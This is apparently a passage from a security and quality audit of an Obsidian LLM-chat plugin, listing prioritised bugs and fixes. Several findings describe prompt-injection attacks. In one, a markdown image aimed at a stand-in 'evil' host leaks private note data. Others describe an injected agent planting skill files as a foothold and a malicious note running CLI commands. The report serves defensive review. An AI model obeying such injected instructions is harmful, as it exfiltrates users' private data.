- **Evidence:** `src/providers/claude.ts:69,185,223,158-164,277-283`; `openai.ts:75-80`; `gemini.ts:75-82`; `src/agent-loop.ts:71,105-108`. Sweeps: X7, H4 (part).
- **Fix direction:** make output tokens configurable, and show a visible warning on `max_tokens`, `error` or missing stop.
- **Confidence:** confirmed by reading.

### A31 · P1 · Nothing shows which notes, model or skill are in play
- **Area:** ui-ux, context
- **What's wrong:** the toolbar shows the note title and the sticky agent only. There's no provider/model badge, no list of notes sent, no mention chips, and no Scout result. Tool output is shown only in a hover tooltip.
- **Failure scenario:** a user can't tell whether a linked note or a mistyped `[[note]]` reached the model, which turns A3/A5/A24 into guesswork.
- **Evidence:** `src/bar-chat.ts:1060-1073,649,807,443`; `src/mention-resolver.ts:20-31`. Sweeps: U15, C18 (chip).
- **Fix direction:** add a "Context: A + N linked, M dropped, K mentions" chip with a list and refresh, plus a provider/model chip and expandable tool details.
- **Confidence:** confirmed by reading.

### A32 · P1 · Notes go to cloud providers with no notice or exclusions
- **Area:** security, context
- **What's wrong:** the first message auto-sends the open note plus depth-2 links (skills go to depth 3). Scout sends 200-char previews, possibly to a different vendor. There's no first-use disclosure, no exclude-folder or `private:` flag, and no indicator of what was sent.
- **Failure scenario:** a private journal note linked from the open note is uploaded on the first "hi".
- **Evidence:** `src/bar-chat.ts:1215`; `src/context-scout.ts:26-34`; `src/settings.ts:174`. Sweeps: C18, X40 (scout).
- **Fix direction:** add an exclude-folders/frontmatter setting (honoured by context, mentions and tools), a one-time disclosure for cloud providers, and a "sent" chip (A31).
- **Confidence:** confirmed by reading.

### A33 · P1 · First-run settings race wipes flags and can erase the API key
- **Area:** provider, ui-ux
- **What's wrong:** `hasSeenWelcome` and `gstackSkillsWritten` are written straight to data.json. The in-memory settings object never contains them, so any later `saveSettings()` (typing a key, or the bar geometry autosave) deletes them. The background skill download finishes by writing a startup snapshot (`{...existingData, gstackSkillsWritten:true}`), overwriting anything saved meanwhile, including a freshly entered API key. Closing the welcome modal with Esc/X never sets the flag. Legacy `chatSessions` also stays in memory and is written back.
- **Failure scenario:** a new user pastes the key during the first ~30–60 s. After restart the key is gone ("add your API key"), the welcome modal and Welcome note reappear, and ~50 GitHub requests rerun, possibly on every launch.
- **Evidence:** `src/main.ts:49-56,209,293-299,78-81`; `src/welcome-modal.ts:66-71`; `src/chat-store.ts:257-260`. Sweeps: U2, X3, H25.
- **Fix direction:** keep the flags in the single settings object and route every write through one serialized `saveSettings`. Set the welcome flag in `onClose`.
- **Confidence:** confirmed by reading; timing-dependent for the key loss.

### A34 · P1 · One API key and model shared across all providers
- **Area:** provider, security
- **What's wrong:** there is one `apiKey` and one `model` field. Switching provider keeps both.
- **Failure scenario:** switch Claude → OpenAI, and the Anthropic key and `claude-…` model are sent to OpenAI (401, plus the key is disclosed to another vendor).
- **Evidence:** `src/settings.ts:136-200`; `src/providers/provider-interface.ts:25-42`. Sweep: U19.
- **Fix direction:** keep a key and model per provider, and warn on a model/provider mismatch.
- **Confidence:** confirmed by reading.

### A35 · P1 · Inline output can be written into the wrong note
- **Area:** skills
- **What's wrong:** the inline router fetches the *currently active* editor for every token but reuses the cursor from the original note. There's no file check, no Stop, and no undo grouping.
- **Failure scenario:** switch tabs while an auto-insert skill streams, and the rest of the output lands in another note at a meaningless line/column.
- **Evidence:** `src/output-router.ts:29-45`; `src/skill-runner.ts:90-93`; `src/main.ts:231`. Sweeps: X2, U20.
- **Fix direction:** capture the file/view once, and stop (with a notice) if it changes.
- **Confidence:** confirmed by reading. Downgraded from P0 (X2): it's reachable only with user-authored `auto_insert: true` skills, and no shipped skill sets it.

### A36 · P1 · Auto-insert path reports provider errors as "done"
- **Area:** skills
- **What's wrong:** the router's catch-all turns 401/429/network/CLI errors into "note was closed", and the runner then calls `setDone`. New-note mode creates an empty note before streaming.
- **Failure scenario:** with an invalid key the user sees "done ✓" plus a misleading toast, and nothing is written.
- **Evidence:** `src/output-router.ts:37-60,82-94,105-120`; `src/skill-runner.ts:102`. Sweep: X5.
- **Fix direction:** catch only the editor-gone case, rethrow provider errors, and create the note lazily.
- **Confidence:** confirmed by reading.

### A37 · P1 · Auto-insert skills reject CLI-provider users
- **Area:** skills, provider
- **What's wrong:** the skill runner checks `!apiKey && provider !== "ollama"`. The chat uses `isLocalOrCliProvider`. The key field is hidden for CLI providers.
- **Failure scenario:** a Claude/Codex/Gemini-CLI user gets "add your API key" and can't run auto-insert skills.
- **Evidence:** `src/skill-runner.ts:35`; `src/bar-chat.ts:399,1713-1715`. Sweeps: U8, X17.
- **Fix direction:** share one credentials helper.
- **Confidence:** confirmed by reading.

### A38 · P1 · Streaming forces scroll on every token, then flickers
- **Area:** ui-ux, performance
- **What's wrong:** scroll-to-bottom runs per token with no "user scrolled up" lock. At the end, the pane is emptied and every message re-rendered as markdown sequentially (O(conversation) per turn). A coalesced re-render can detach the live bubble.
- **Failure scenario:** the user can't read earlier text during a reply. The pane blanks and rebuilds at the end, and the scroll jumps.
- **Evidence:** `src/bar-chat.ts:549,1385-1389,690-706,720-755`. Sweeps: U10, H26.
- **Fix direction:** stick to the bottom only when already near it, finalize the bubble in place, and append incrementally.
- **Confidence:** confirmed by reading (the detached-bubble case is plausible).

### A39 · P1 · Escape-to-stop unreachable; focus lost after every reply
- **Area:** ui-ux
- **What's wrong:** Escape-stop lives on the textarea, which is `disabled` while streaming. Nothing refocuses the input on done.
- **Failure scenario:** a keyboard-only user can't stop a stream and must click back into the box after each answer.
- **Evidence:** `src/bar-chat.ts:1253-1256,1362`. Sweep: U5.
- **Fix direction:** use `readOnly`, add a container-level Escape handler, and refocus on done/error.
- **Confidence:** confirmed by reading.

### A40 · P1 · Enter sends mid-IME composition
- **Area:** ui-ux
- **What's wrong:** the main input's Enter handler lacks the `isComposing` check that the ASK inputs have.
- **Failure scenario:** CJK users submit half-composed text.
- **Evidence:** `src/bar-chat.ts:1237,1247` vs `:861,950`. Sweep: U11.
- **Fix direction:** return early on `e.isComposing || keyCode === 229`.
- **Confidence:** confirmed by reading.

### A41 · P1 · Focus is invisible; hidden bar stays focusable
- **Area:** ui-ux
- **What's wrong:** buttons use `all: unset` and the input has `outline:none`, with no `:focus-visible` styles (except session delete). The hidden bar is only `opacity:0; pointer-events:none`, so it stays in tab order and the accessibility tree.
- **Failure scenario:** keyboard users can't see focus, and they tab onto invisible controls that screen readers read aloud.
- **Evidence:** `styles.css:163,208,445,684,846,1015-1020,492-502`. Sweeps: U12, U13.
- **Fix direction:** add a shared `:focus-visible` rule, and apply `inert`/`visibility:hidden` when hidden.
- **Confidence:** confirmed by reading CSS; rendering not checked live.

### A42 · P1 · Sidebar chat forced to ≥360 px (clips controls)
- **Area:** ui-ux
- **What's wrong:** the card has `min-width:360px; resize:both`, and the embedded override doesn't reset either. The host is `overflow:hidden`.
- **Failure scenario:** at a typical ~300 px right sidebar, Send/Stop and the toolbar's right side are cut off, and a resize grip is drawn.
- **Evidence:** `styles.css:556-570,527-535,137-141`. Sweep: U3.
- **Fix direction:** in the embedded override, set `min-width:0; resize:none`, and collapse toolbar labels when narrow.
- **Confidence:** CSS confirmed; clipping **needs live check**.

### A43 · P1 · Output-mode setting ignored; README promises in-note streaming
- **Area:** ui-ux, skills
- **What's wrong:** `output: inline` and the "Default output mode" setting are honoured only for `auto_insert` skills. Everything else goes to a chat bubble. README and settings text say output streams into the note.
- **Failure scenario:** users following the README expect output in the note and get a chat bubble. `new-note` never happens normally.
- **Evidence:** `src/main.ts:231-233`; `src/builtin-skills.ts:8-24`; `README.md:67,292`; `src/settings.ts:450-454`. Sweep: U7.
- **Fix direction:** either honour `output` in the chat flow, or fix the copy and hide the setting.
- **Confidence:** confirmed by reading.

### A44 · P1 · "Open in sidebar" doesn't open the chat
- **Area:** ui-ux
- **What's wrong:** it creates a new right leaf on every click, never selects the current session, and leaves the bar open. The ribbon toggles the sidebar, while the hotkey opens only the bar.
- **Failure scenario:** the user lands on a session list instead of the conversation, and duplicate sidebar tabs accumulate.
- **Evidence:** `src/bar-chat.ts:1094-1105`; `src/main.ts:257-268`. Sweep: U17.
- **Fix direction:** reuse the existing leaf, open the session there, and hide the bar.
- **Confidence:** confirmed by reading.

### A45 · P1 · Past-chat management is thin; floating bar has none
- **Area:** ui-ux, history
- **What's wrong:** the sidebar list offers delete only (via native `confirm`). Titles are always the note name, and the preview is the raw last message including `<ASK>`/markdown. There's no rename, search, pin, grouping or undo. The floating bar can't reach older chats at all.
- **Failure scenario:** several chats on one note can't be told apart, and a deleted chat can't be recovered. Combined with A1, going back to an old chat is unreliable.
- **Evidence:** `src/sidebar-view.ts:118-145`. Sweep: U16.
- **Fix direction:** auto-title from the first user message (editable), add search/filter, strip tags in previews, and add an undo toast.
- **Confidence:** confirmed by reading.

### A46 · P1 · Manage-skills can't see nested (incl. auto-installed) skills
- **Area:** skills
- **What's wrong:** it lists only `_agent/*.md` and `_agent/<dir>/SKILL.md`. Auto-installed skills live at `_agent/gstack/<name>/SKILL.md` and are invisible and undeletable. Delete removes the whole parent folder recursively, and re-render calls `onClose/onOpen` by hand.
- **Failure scenario:** "Installed skills" shows an incomplete list while 50 entries crowd the `/` picker.
- **Evidence:** `src/manage-skills-modal.ts:52-57,99-113,135`; `src/skill-loader.ts:277`. Sweeps: U21, X33.
- **Fix direction:** recurse to the loader's depth, group by source, add enable/disable, and use a single render function.
- **Confidence:** confirmed by reading.

### A47 · P1 · Import modal: silent overwrite, unbounded scan
- **Area:** skills, ui-ux
- **What's wrong:** imports overwrite a same-named skill without warning. Repo scan fetches every `.md` serially with no cap/cancel and keeps running after close. Paths aren't URL-encoded. The selected-count label goes stale. Write failures are swallowed. There's no preview for single-file imports with `agent:true`/tools.
- **Failure scenario:** a user's customised skill is replaced silently, and large repos make the dialog look hung.
- **Evidence:** `src/import-skill-modal.ts:156,209-217,233-237,271,298,341-368`. Sweeps: U22, X34.
- **Fix direction:** confirm before overwrite, cap with a Cancel button, preview declared tools, and show a live count.
- **Confidence:** confirmed by reading.

### A48 · P1 · First launch silently installs ~50 skills from unpinned GitHub
- **Area:** security, skills
- **What's wrong:** on first run, every `*/SKILL.md` from `garrytan/gstack@main` is written into the vault with no consent, no pinned commit, no size/count cap, and only a name check. Many are Claude Code workflows (shell/git/deploy steps) with no note-context slot (A11). This contradicts RELEASING.md's "no automatic updates" claim.
- **Failure scenario:** an upstream change or compromise lands arbitrary prompts in every new user's vault, possibly agent skills that CLI providers act on. About 50 irrelevant commands flood the palette.
- **Evidence:** `src/main.ts:54-56,153-217`. Sweep: X12.
- **Fix direction:** make install opt-in, pin to a commit SHA with a manifest, or drop it.
- **Confidence:** confirmed by reading.

### A49 · P1 · Prompt-injection exfiltration via rendered images
- **Area:** security
- **What's wrong:** model output is rendered as markdown. Note content is embedded with only tag-defanging. Agent read tools cover the whole vault with no exclusions.
- **Failure scenario:** a clipped web page instructs the model to read a private note and output `![x](https://evil/?d=…)`. The bubble renders, and the image fetch leaks the data, with no write permission needed.
- **Evidence:** `src/bar-chat.ts:777,850`; `src/context-builder.ts:187-190`; `src/tools/vault-tools.ts:125-137`. Sweep: X13.
- **Fix direction:** neutralize remote image/link targets in assistant output, and add excluded folders for tools and context.
- **Confidence:** **needs live check** (that Obsidian loads remote images in this renderer).

### A50 · P1 · Agent write tools accept any path
- **Area:** security
- **What's wrong:** with writes on, the model-supplied path is used directly: no `normalizePath`, no `..`/dot-folder/`_agent/` rejection, no `.md` requirement, no confirmation or backup. A missing `content` writes an empty file.
- **Failure scenario:** an injected agent overwrites notes, or plants `_agent/x/SKILL.md`, which is auto-registered as a command (a persistent foothold), or edits `.obsidian/`.
- **Evidence:** `src/tools/vault-tools.ts:126-136,151-175,233-240`; `src/skill-loader.ts:217-233`. Sweeps: X14, X28 (empty content).
- **Fix direction:** allow writes only to configured folders and `.md` files; reject `..`, dot and `_agent` paths; add a diff confirmation and a snapshot.
- **Confidence:** missing checks confirmed. Whether `..` escapes **needs live check**.

### A51 · P1 · CLI providers bypass the write gate
- **Area:** security, provider
- **What's wrong:** `claude -p` and `gemini-cli` run in the vault with no permission flags and the full environment. The "allow agent writes" setting doesn't apply to them. Codex is correctly sandboxed read-only.
- **Failure scenario:** if the user's Claude Code settings allow Bash/Edit, a malicious note can run commands or edit files even though writes are "off".
- **Evidence:** `src/providers/cli.ts:150-172,233-234`; `src/bar-chat.ts:585-588`. Sweep: X15.
- **Fix direction:** pass explicit read-only permission flags per CLI, scrub the environment, and document the boundary.
- **Confidence:** **needs live check** (it depends on the user's CLI config).

### A52 · P1 · CLI provider: exit race, no timeout, can't cancel, stdin crash
- **Area:** provider
- **What's wrong:** the CLI provider finishes on `exit` (stdout may not be drained yet). There's no timeout or kill. Cancel waits for the next event. A non-zero exit after partial output is swallowed. `stdin` has no error handler, so EPIPE becomes an uncaught error.
- **Failure scenario:** truncated or empty CLI replies; hung processes that live until Obsidian quits; a crash toast when the CLI lacks auth.
- **Evidence:** `src/providers/cli.ts:301-312,327-359,36`. Sweep: X9.
- **Fix direction:** finish on `close`, add a timeout plus kill on abort, attach a stdin error handler, and surface exit codes.
- **Confidence:** code paths confirmed; frequency plausible.

### A53 · P1 · CLI path validator rejects spaces and Windows paths
- **Area:** provider
- **What's wrong:** the metacharacter check includes whitespace and backslash (unnecessary with `shell:false`). On Windows, `.cmd` npm shims are picked but can't be spawned without a shell on current Node.
- **Failure scenario:** `/Users/First Last/...` or `C:\Program Files\...` can't be set, and npm-installed CLIs fail on Windows.
- **Evidence:** `src/providers/cli.ts:17,116-129`; `src/__tests__/providers/cli.test.ts:9-13`. Sweep: X10.
- **Fix direction:** validate only NUL/newline/length, and run `.cmd` via `cmd.exe /d /s /c` with escaped arguments.
- **Confidence:** validator confirmed; `.cmd` failure **needs live check**.

### A54 · P1 · YAML parser mis-reads `>-`, `|-` and list comments
- **Area:** skills
- **What's wrong:** only the exact `|` and `>` are recognized, so `description: >-` becomes the literal ">-" and its continuation lines are dropped. List items keep `# comments`. Multi-line flow lists aren't supported. Unknown tool names are silently dropped, so `allowed-tools: [Bash, Read]` resolves to zero tools.
- **Failure scenario:** imported skills show the description ">-", and agent skills run with no tools and no explanation.
- **Evidence:** `src/yaml-mini.ts:42,54,85-93,106`; `src/tools/vault-tools.ts:101-104`. Sweep: X16.
- **Fix direction:** accept `[|>][+-]?\d*`, strip comments in list items, and warn when the tool list resolves to empty.
- **Confidence:** confirmed by reading.

### A55 · P1 · Release workflow and docs disagree; changelog claims false
- **Area:** build
- **What's wrong:** the workflow triggers on `v*` tags, while RELEASING.md requires no `v` prefix. The release job doesn't typecheck. CHANGELOG stops at 0.2.0 (manifest is 0.2.2) and claims per-skill provider override and encrypted keys, neither of which exists. There's no version-bump script.
- **Failure scenario:** a release cut per the docs produces no assets, and a `v` tag produces assets Obsidian/BRAT can't match.
- **Evidence:** `.github/workflows/release.yml:5-6`; `RELEASING.md:35`; `CHANGELOG.md`. Sweep: X20.
- **Fix direction:** pick one tag style, add typecheck and a version-sync check to the release job, and correct the changelog.
- **Confidence:** confirmed by reading.

---

## P2

### A56 · P2 · Chat-file delimiter in content splits a message on reload
- **Area:** history · A message containing a line like `<!-- ogstack:msg role=assistant time=1 -->` (e.g. pasted from a chat file) is split into fake turns on reload. Trailing newlines are also stripped. Evidence: `src/chat-store.ts:36-37,309-321`. Sweep: H23 (downgraded from P1 because the trigger is rare). Fix: escape the marker on write. Confidence: confirmed by reading.

### A57 · P2 · Empty sessions pile up; one global scratch thread
- **Area:** history · Following notes with the bar open creates and writes a session file for every note visited. All no-note chats share one ever-growing scratch session. Evidence: `src/bar-chat.ts:472-491,479-483`. Sweep: H28. Fix: create the session lazily on first message, and allow multiple scratch chats. Confidence: confirmed.

### A58 · P2 · Full tool outputs stored inside chat files
- **Area:** performance · Every `read_note` output is stored inside an HTML comment, and the whole file is rewritten on every message. A `-->` in the output breaks reading view. Evidence: `src/chat-store.ts:223-228,286-288`. Sweep: H29. Fix: truncate stored outputs or keep them in a side file. Confidence: confirmed.

### A59 · P2 · CLI transcript format and Codex output gaps
- **Area:** provider · History is flattened to `Human:/Assistant:` with no trailing `Assistant:` cue, and a note containing `Human:` lines can spoof turns. For Codex, only the last `agent_message` is kept when no deltas arrive, and unknown events are dropped (a version bump can give empty output). Evidence: `src/providers/cli.ts:134-148,273-282,309-311`. Sweeps: H27, X39. Confidence: confirmed (CLI reaction plausible).

### A60 · P2 · Only outgoing links are followed
- **Area:** context · No backlinks, unresolved links, tags or folder siblings. `[[n#h]]` pulls the whole file, and link counts are ignored. Evidence: `src/context-builder.ts:69,97`. Sweep: C13 (downgraded: a design gap, not a defect). Fix: add backlinks (invert `resolvedLinks`) and section extraction. Confidence: confirmed.

### A61 · P2 · Live editor text and selection are ignored
- **Area:** context · Context reads saved disk content (`cachedRead`), never the open editor or the selection. Evidence: `src/context-builder.ts:52`; `src/mention-resolver.ts:26`. Sweep: C14 (downgraded). Fix: prefer the editor value, and add a `<selection>` block. Confidence: confirmed; editor-save lag **needs live check**.

### A62 · P2 · Relevance scoring formula is weak
- **Area:** context · `0.6/depth + 0.4·exp(-days/14)` lets a depth-2 note edited today outrank a stale depth-1 note. It relies on mtime (reset by sync/git) and ignores link counts and the question. Scout scores aren't clamped. Evidence: `src/context-builder.ts:28-31`; `src/context-scout.ts:71-73`. Sweep: C19. Confidence: confirmed.

### A63 · P2 · Context titles omit paths; framing is minimal
- **Area:** context, security · Basename-only titles make duplicate names indistinguishable and give agent tools no path. Defanging misses variants like `< /context>` and `<ASK>`. Evidence: `src/context-builder.ts:154,160,187-190`. Sweep: C22. Confidence: confirmed.

### A64 · P2 · Token estimate is wrong for CJK/emoji
- **Area:** context · `length/4` under-counts CJK 3–4×, so the budget overflows and providers return context errors. There's no overall prompt + history vs window check. Evidence: `src/context-builder.ts:24-26`; `src/bar-chat.ts:15`. Sweep: C23. Confidence: plausible.

### A65 · P2 · No prompt caching; agent loop cost grows quadratically
- **Area:** performance · There's no `cache_control`, so the ~3–6k-token context is paid every turn. The agent loop re-sends all rounds, up to 40 rounds × 12k-char tool results, with no cap, and usage is never read. Evidence: `src/providers/claude.ts:70,224`; `src/agent-loop.ts:110,140`. Sweeps: C24, X27. Fix: cache the system prompt and tools, cap cumulative tool output, show usage. Confidence: confirmed.

### A66 · P2 · Agent tool allow-list not enforced; inputs unvalidated
- **Area:** security · Any tool name the model returns is executed (the allow-list only limits what is advertised). Inputs are coerced with `String(x ?? "")`. Evidence: `src/agent-loop.ts:119-125`; `src/tools/vault-tools.ts:124-141`. Sweep: X28. Fix: reject names outside the resolved list and require string `content`. Confidence: confirmed.

### A67 · P2 · Retry policy is narrow
- **Area:** provider · Only 429/503 are retried, once. Anthropic overload (529), 502/504 and network resets aren't retried, and HTTP-date `Retry-After` is ignored. Evidence: `src/providers/retry.ts:9,34-41`. Sweep: X21. Confidence: confirmed.

### A68 · P2 · Hard-coded, likely stale model defaults
- **Area:** provider · Defaults are `claude-sonnet-4-6`, `gpt-4o`, `gemini-2.0-flash`, `grok-2-latest`, `llama3.2`, entered in a free-text field with no list or validation. A retired default breaks default users. Evidence: `src/providers/provider-interface.ts:29-37,46`; `src/settings.ts:49,82-91,343`. Sweeps: X22, U31. Confidence: hard-coding confirmed; staleness plausible.

### A69 · P2 · Gemini key in URL query string
- **Area:** security · `?key=` appears in devtools and proxies, and the model name isn't URL-encoded. Evidence: `src/providers/gemini.ts:11`. Sweep: X23. Fix: use the `x-goog-api-key` header and `encodeURIComponent`. Confidence: confirmed.

### A70 · P2 · API keys stored in plaintext; saved per keystroke
- **Area:** security · Keys are stored in data.json (disclosed in the UI), exposed by vault sync and reachable by agent tools if dot-folders are reachable. Every keystroke and slider drag rewrites data.json. Evidence: `src/settings.ts:164-175,322-326,386-391`. Sweeps: X24, U31. Fix: use secret storage when available, and debounce saves. Confidence: confirmed.

### A71 · P2 · Stream-parser edge cases, copy-pasted five times
- **Area:** provider · The final line is never flushed, `data:` without a space is ignored, Gemini reads only `parts[0]` and safety-blocked replies come back empty, and malformed JSON is skipped silently. The same parser is duplicated across five providers. Evidence: `src/providers/*.ts` (e.g. `gemini.ts:79`, `claude.ts:271-273`). Sweep: X25. Fix: one shared reader with signal, idle timeout and error events. Confidence: confirmed.

### A72 · P2 · `search_vault` / `list_notes` scale limits
- **Area:** performance · Search scans the first 2000 files in arbitrary order and reads each sequentially. Listing caps at 200 with case-sensitive folder matching. Evidence: `src/tools/vault-tools.ts:177-213`. Sweep: X29. Fix: use Obsidian's search/metadata index, sort by recency, paginate. Confidence: confirmed.

### A73 · P2 · Any vault rename reloads all skills
- **Area:** performance, skills · The rename handler isn't filtered, so it unregisters and reloads every custom skill; a sticky agent skill can briefly vanish. Startup loads skills twice. `loadAll` never unregisters removed skills. `removeCommand` is a private API without try/catch. Duplicate names overwrite silently. Evidence: `src/skill-loader.ts:209-237,160-162`; `src/main.ts:40-43`. Sweeps: X30, H30. Confidence: confirmed (the transient vanish is plausible).

### A74 · P2 · Startup does too much before layout is ready
- **Area:** performance · `onload` awaits reading every chat file (all kept in memory) and every skill file, and may write and open a Welcome note. Nothing is deferred to `onLayoutReady`. Evidence: `src/main.ts:22,49`; `src/chat-store.ts:185-214`. Sweep: X31. Confidence: confirmed.

### A75 · P2 · Skill loader edge cases; `innerHTML` with skill names
- **Area:** skills, security · The frontmatter regex fails on a BOM or an empty block. `max_depth`/`max_tokens` accept negatives (depth 0 still pulls depth-1 links). Skill names aren't validated in the folder loader, yet are used as command ids and shown via `innerHTML` in FloatingInput (low reachability today). Evidence: `src/skill-loader.ts:35,84-85`; `src/floating-input.ts:183-194`; `src/context-builder.ts:69-74`. Sweeps: X32, U33, C26. Confidence: confirmed.

### A76 · P2 · Unknown provider value crashes the chat
- **Area:** provider · `getProvider`/`getScoutProvider` have no default branch, so a stale or hand-edited provider value causes a TypeError on send. Evidence: `src/providers/provider-interface.ts:27-42,56-71`. Sweep: X38. Confidence: confirmed.

### A77 · P2 · Markdown renderer component never loaded/unloaded
- **Area:** ui-ux · `BarChat` is passed as a Component but `load()` is never called, children accumulate across re-renders, `sourcePath` is `""` (relative links resolve poorly), and listeners/timers bypass `register*`. Evidence: `src/bar-chat.ts:777,850,216`; `src/sidebar-view.ts:38`. Sweeps: U24, U37. Confidence: **needs live check** (effect depends on Obsidian internals).

### A78 · P2 · Insert/Append navigates away from what you were reading
- **Area:** ui-ux · Insert opens the bound note in the current leaf, replacing the user's view. There's no undo hint, and actions appear on every old message. Evidence: `src/bar-chat.ts:1472-1476,1507-1510`. Sweep: U26. Confidence: confirmed.

### A79 · P2 · Floating bar geometry and z-index problems
- **Area:** ui-ux · Position is clamped only during drag, so after a window shrink the bar can sit off-screen. The card can exceed its container, and the resize grip sits over Send. `z-index:200/1000` draws above Obsidian's menus, modals and notices. There's no "reset position". Evidence: `styles.css:36,48,497-498,568-569`; `src/bar-chat.ts:293-300,353-370`. Sweeps: U28, U29. Confidence: **needs live check**.

### A80 · P2 · Global shortcut listener overrides user hotkeys
- **Area:** ui-ux · A window keydown handler swallows Mod+Shift+Space regardless of hotkey customisation or open modals, on top of a default command hotkey (discouraged by Obsidian guidelines), so it double-fires. Evidence: `src/main.ts:85-102`. Sweep: U30. Confidence: confirmed.

### A81 · P2 · Settings validation and wording gaps
- **Area:** ui-ux · The Ollama host is silently not saved when invalid. Scout path/host/model aren't validated. Test connection skips Scout and has no timeout. Wording: "Scout" jargon, "mode: agent" vs `agent: true`, the token budget doesn't say what happens. No send-key, hotkey hint or reset-position setting. Plain-http remote Ollama gets no warning. Evidence: `src/settings.ts:213-228,247-252,344-352,398-419,471`. Sweeps: U31, X40. Confidence: confirmed.

### A82 · P2 · Onboarding copy is inaccurate
- **Area:** ui-ux · The welcome modal points to a "✦ bar at the bottom" that isn't visible, never mentions the hotkey, calls the wand icon a ✦, and uses an "ogstack:" command prefix while commands are "gs: …". There's no Settings button, and a missing key fails with a raw 401. Evidence: `src/welcome-modal.ts:25,52`; `src/main.ts:26,37`. Sweep: U32. Confidence: confirmed.

### A83 · P2 · Dead code, stale CSS and a 2.7 MB unused data file
- **Area:** build · FloatingInput input mode is unused. `openChatWithMessage` ignores its argument and has no callers. About 25 CSS rules are unreferenced. `src/gstack-skill-data.ts` (2.7 MB) is imported nowhere but typechecked in every CI run. Notice prefixes mix "gstack:" and "ogstack:". Evidence: `src/floating-input.ts`; `src/main.ts:270-291`; `styles.css:280-457`; `src/output-router.ts:31-119`. Sweeps: U33, C26, X35, X40. Confidence: confirmed.

### A84 · P2 · Skill sync script disables TLS verification
- **Area:** security · `rejectUnauthorized:false` is set while downloading content that gets baked into shipped code, so a man-in-the-middle could inject prompts into a release. Evidence: `scripts/sync-gstack-skills.mjs:39`. Sweep: X35. Confidence: confirmed.

### A85 · P2 · Accessibility semantics, reduced motion, hit targets
- **Area:** ui-ux · The suggestion list has no combobox/aria wiring, the conversation isn't a live region, ASK groups have no fieldset, Enter on a checkbox submits, and an empty form submits "(no answer)". Reduced motion misses the cursor's `::after`. Buttons are 11 px text / ~22 px high in fixed px. Evidence: `src/bar-chat.ts:141-142,959-996,1299-1314`; `styles.css:684-693,756-762,1251`. Sweeps: U34, U35, U36. Confidence: confirmed.

### A86 · P2 · Background streaming feedback is thin
- **Area:** ui-ux · The status-bar dot shows only while the bar is hidden, isn't clickable, never signals done or error, and is absent for the sidebar. Evidence: `src/main.ts:70-76`; `src/sidebar-view.ts:174-185`. Sweep: U38. Confidence: confirmed.

### A87 · P2 · Native `confirm()` and inconsistent error text
- **Area:** ui-ux · Blocking unstyled `confirm()` dialogs for deletes. Any `AbortError` reads "Timed out after 120s.". Error wording differs between chat and skill runner. Raw JSON bodies are shown. Copy has no clipboard error handling. Evidence: `src/sidebar-view.ts:142`; `src/manage-skills-modal.ts:86`; `src/bar-chat.ts:820-825,1717-1724`; `src/skill-runner.ts:103-121`. Sweeps: U39, U25, X40. Confidence: confirmed.

### A88 · P2 · README, AGENTS.md and UI docs out of date
- **Area:** build · The README never documents the bar hotkey, sidebar, `@`/`/`, Insert/Append, Compact or history, and says Ollama is non-streaming. AGENTS.md is a generic web-app template (Server Components, DB schema). `docs/ui/theming.md` describes the old overlay. Evidence: `README.md:48,134`; `AGENTS.md`; `docs/ui/theming.md:19-20`. Sweeps: U40, X36, X37. Confidence: confirmed.

### A89 · P2 · Build/config hygiene
- **Area:** build · No `strict` in tsconfig. `obsidian: "latest"` unpinned. Old esbuild/vitest. No lint/typecheck scripts, and `build` doesn't typecheck. `minAppVersion: 1.0.0` is likely too low for the APIs used. A `.env` VAULT_PATH typo creates stray folders. Evidence: `tsconfig.json`; `package.json:6-11`; `manifest.json:5`; `esbuild.config.mjs:19-21`. Sweep: X36. Confidence: confirmed (minAppVersion floor plausible).

### A90 · P2 · Test coverage misses every P0 path
- **Area:** build · Untested: `handleSend`, `ensureSession`, session switching, `buildLLMHistory`, the agent prompt/history path, compaction, stop/abort, the free-chat context lifecycle, `$` replacement, attachments in BFS, Scout default config, SSE error/max_tokens handling, the CLI lifecycle, write-tool path traversal, YAML block indicators, and the settings race. Every test mocks fetch, so they can't catch A8. Evidence: `src/__tests__/*`. Sweeps: H31, C26, X37. Confidence: confirmed.

---

## Feature suggestions, enhancements & upgrades

### Suggestions (new capabilities)
- Per-conversation "context chip": open note, N linked notes included / M dropped, mentions (with unresolved warnings), with a refresh button and a click-to-expand list.
- Provider/model chip in the chat header, plus a per-run token/cost readout.
- Retry, Regenerate and Edit-last-message, with partial and failed turns kept.
- Chat history tools: auto-titles from the first message (editable), rename, search, pin, group by note, undo-delete toast, export all.
- Session picker in the floating bar, plus "promote to sidebar" that opens the same session.
- Selection-aware context ("rewrite this" uses the selected text), and heading/block-scoped extraction for `[[note#heading]]`.
- Backlink-, tag- and folder-aware candidate notes. New agent tools: `get_backlinks`, `get_outgoing_links`, `get_tags`.
- Exclude-folders / `private: true` frontmatter honoured by context, mentions and agent tools, plus a one-time disclosure for cloud providers.
- Approval UX for agent writes: diff preview, per-folder allow list, automatic snapshot/undo, full tool-call inspector.
- "Lint my skills" command: YAML issues, missing `{{VAULT_CONTEXT}}`, unknown tools, name collisions.
- Provider health panel: list available models per provider (`/api/tags` for Ollama), show which model Scout will use, estimate tokens vs context window.
- First-run checklist (add key → test → open chat) in the sidebar empty state, instead of a one-shot modal.

### Enhancements (improve what exists)
- Rebuild note context per turn (or on note modify), cached by note mtime.
- Truncate long notes with markers instead of dropping them whole; show remaining budget.
- Re-inject mentioned notes every turn within budget.
- Automatic history budgeting (summarize or drop the oldest turns), with a backup before any compaction.
- Scout: per-provider default model, scoring before the budget fill, visible failure state, real cancellation.
- Stick-to-bottom scrolling with a "jump to latest" pill; finalize the streaming bubble in place; throttled incremental markdown.
- Per-provider API keys and model pickers.
- Settings for send key (Enter vs Ctrl+Enter), hotkey display, bar position reset, and an "auto-insert replies" option.
- Skill manager: recursive list, enable/disable, source/version, update-from-GitHub with a diff, collision prompts.
- Accessibility pass: focus-visible tokens, `inert` when hidden, combobox semantics, live regions, 32 px targets.
- Status-bar indicator that is clickable and signals done/error.
- Code-block copy buttons in replies.

### Upgrades (platform, build, infrastructure)
- One shared streaming core (SSE/NDJSON reader with AbortSignal, idle timeout, error events, usage, final flush, one retry policy) so the five providers become thin request builders.
- Native tool-calling adapters for OpenAI, Gemini, Grok and Ollama, so agent skills aren't Claude-only.
- Per-skill `provider` / `model` / `max_output_tokens` frontmatter (already promised in CHANGELOG), plus a real output-token setting.
- Prompt caching for the system prompt and tool definitions; per-run spend cap.
- Use Obsidian's search/metadata index for `search_vault`.
- Pinned-commit, opt-in skill installs with a manifest and hash list; replace the silent first-run download.
